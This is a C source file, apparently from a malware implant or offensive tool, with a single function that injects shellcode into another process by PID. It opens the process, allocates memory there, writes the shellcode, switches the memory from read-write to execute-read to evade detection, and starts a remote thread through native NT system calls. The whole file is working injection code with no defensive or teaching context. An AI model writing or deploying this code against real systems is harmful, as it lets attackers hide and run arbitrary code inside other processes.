#include "Inject.h"
#include "Globals.h"
#include "Common.h"
#include "Memory.h"

bool RemoteThreadInject(DWORD pid, ShellCode* sc) {
    if (!pid || !sc || !sc->len) {
        return false;
    }

    HANDLE hProcess = NULL;
    CLIENT_ID ClientId = { 0 };
    ClientId.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    OBJECT_ATTRIBUTES ObjectAttributes = { 0 };
    ObjectAttributes.Length = sizeof(OBJECT_ATTRIBUTES);

    if (NT_SUCCESS(API.NtOpenProcess(&hProcess, PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE, &ObjectAttributes, &ClientId))) {
        PVOID RegionAddress = NULL;
        SIZE_T RegionSize = sc->len;
        if (NT_SUCCESS(API.NtAllocateVirtualMemory(hProcess, &RegionAddress, 0, &RegionSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE))) {
            if (NT_SUCCESS(API.NtWriteVirtualMemory(hProcess, RegionAddress, sc->code, sc->len, NULL))) {
                ULONG old_protect = 0;
                if (NT_SUCCESS(API.NtProtectVirtualMemory(hProcess, &RegionAddress, &RegionSize, PAGE_EXECUTE_READ, &old_protect))) {
                    HANDLE hThread = NULL;
                    if (NT_SUCCESS(API.NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProcess, RegionAddress, NULL, 0, 0, 0, 0, NULL))) {
                        return true;
                    }
                }
            }
        }
    }

    return false;
}
